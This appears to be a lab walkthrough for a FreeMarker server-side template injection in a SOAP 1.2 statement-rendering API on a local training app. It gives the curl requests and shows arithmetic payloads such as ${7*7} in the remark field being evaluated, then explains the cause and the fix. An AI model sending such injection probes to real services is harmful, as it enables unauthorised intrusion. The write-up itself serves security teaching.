# Walkthrough: SOAP 1.2 statement remark (SOAP-03)

**Engine:** FreeMarker 2.3.34 on Java 21 (worker `api-soap-statement`) · **Account:** `marcus.lindqvist` ·
**API:** SOAP 1.2, `http://127.0.0.1:8580/soap/DocumentService`

`xmllint --xpath 'string(//statementHtml)' -` (package `libxml2-utils`) prints the statement unescaped.

## 1. Compare the bindings

Sign in as `marcus.lindqvist` and copy the key from **My account → API access**. DocumentService speaks SOAP 1.1
and SOAP 1.2, and its WSDL has a binding for each:

```bash
curl -s 'http://127.0.0.1:8580/soap/DocumentService?wsdl' \
  | sed -n '/<wsdl:binding/,/<\/wsdl:binding>/p' | grep -E 'wsdl:binding name|soapAction'
```

```
  <wsdl:binding name="DocumentServiceSoap" type="tns:DocumentServiceSoapPortType">
      <soap:operation soapAction="urn:nexaflow:documents#ListDocuments" style="document"/>
      <soap:operation soapAction="urn:nexaflow:documents#GetDocument" style="document"/>
      <soap:operation soapAction="urn:nexaflow:documents#RenderLetter" style="document"/>
  <wsdl:binding name="DocumentServiceSoap12" type="tns:DocumentServiceSoap12PortType">
      <soap12:operation soapAction="urn:nexaflow:documents#ListDocuments" style="document"/>
      <soap12:operation soapAction="urn:nexaflow:documents#GetDocument" style="document"/>
      <soap12:operation soapAction="urn:nexaflow:documents#RenderLetter" style="document"/>
      <soap12:operation soapAction="urn:nexaflow:documents#RenderStatement" style="document"/>
```

`RenderStatement` (*the customer's account statement for the last twelve months, with an optional remark
printed under the account details. SOAP 1.2 only.*) is only on the SOAP 1.2 binding.

## 2. SOAP 1.1 is refused

```bash
curl -s http://127.0.0.1:8580/soap/DocumentService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:documents#RenderStatement"' \
  -H 'X-API-Key: <your key from /account>' \
  --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:d="urn:nexaflow:documents">
  <soap:Body>
    <d:RenderStatement>
      <customerAccount>KRD-10053</customerAccount>
      <remark>Two instalments agreed with Harry Robertson.</remark>
    </d:RenderStatement>
  </soap:Body>
</soap:Envelope>
EOF
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><soap:Fault><faultcode>soap:Client</faultcode><faultstring xml:lang="en">Server did not recognize the value of HTTP Header SOAPAction: urn:nexaflow:documents#RenderStatement.</faultstring><detail><nf:error xmlns:nf="urn:nexaflow:faults"><nf:code>unknown_action</nf:code></nf:error></detail></soap:Fault></soap:Body></soap:Envelope>
```

## 3. Send it as SOAP 1.2

SOAP 1.2 uses the content type `application/soap+xml`, carries the action as a parameter of it, and has its own
envelope namespace:

```bash
curl -s http://127.0.0.1:8580/soap/DocumentService \
  -H 'Content-Type: application/soap+xml; charset=utf-8; action="urn:nexaflow:documents#RenderStatement"' \
  -H 'X-API-Key: <your key from /account>' \
  --data-binary @- <<'EOF' | xmllint --xpath 'string(//statementHtml)' - | grep -o 'Remark</div>[^<]*'
<env:Envelope xmlns:env="http://www.w3.org/2003/05/soap-envelope" xmlns:d="urn:nexaflow:documents">
  <env:Body>
    <d:RenderStatement>
      <customerAccount>KRD-10053</customerAccount>
      <remark>Two instalments agreed with Harry Robertson. ${7*7}</remark>
    </d:RenderStatement>
  </env:Body>
</env:Envelope>
EOF
```

```
Remark</div>Two instalments agreed with Harry Robertson. 49
```

The statement comes back (`RenderStatementResponse` with the balance and `statementHtml`), and `${7*7}` in the
remark printed `49`: FreeMarker syntax was evaluated.

## 4. Compute the designated value

With the two numbers shown on the lab page (here 1077 and 9621):

```bash
curl -s http://127.0.0.1:8580/soap/DocumentService \
  -H 'Content-Type: application/soap+xml; charset=utf-8; action="urn:nexaflow:documents#RenderStatement"' \
  -H 'X-API-Key: <your key from /account>' \
  --data-binary @- <<'EOF' | xmllint --xpath 'string(//statementHtml)' - | grep -o 'Remark</div>[^<]*'
<env:Envelope xmlns:env="http://www.w3.org/2003/05/soap-envelope" xmlns:d="urn:nexaflow:documents">
  <env:Body>
    <d:RenderStatement>
      <customerAccount>KRD-10053</customerAccount>
      <remark>${1077*9621}</remark>
    </d:RenderStatement>
  </env:Body>
</env:Envelope>
EOF
```

```
Remark</div>10361817
```

The lab page reports *The server computed 1077 × 9621 = 10361817 in the api.soap.statement response*.

## 5. Why it works

NexaFlow builds the statement from the customer's invoices and sends it with the remark to the statement service.
`renderVulnerable()` replaces the `${remark}` slot of the statement layout with your remark, so that a remark can
mention `${customer.name}` or `${totals.balance}`, and then parses the result with `new Template(...)`. The
remark is template source.

## 6. The fix

Switch to the patched build and repeat step 4:

```
Remark</div>${1077*9621}
```

`renderSecure()` parses the fixed layout and passes the remark as data, printed HTML-encoded by `${remark}`. The
configuration is locked down as well (`ALLOWS_NOTHING_RESOLVER`, `?api` off, `SimpleObjectWrapper`).
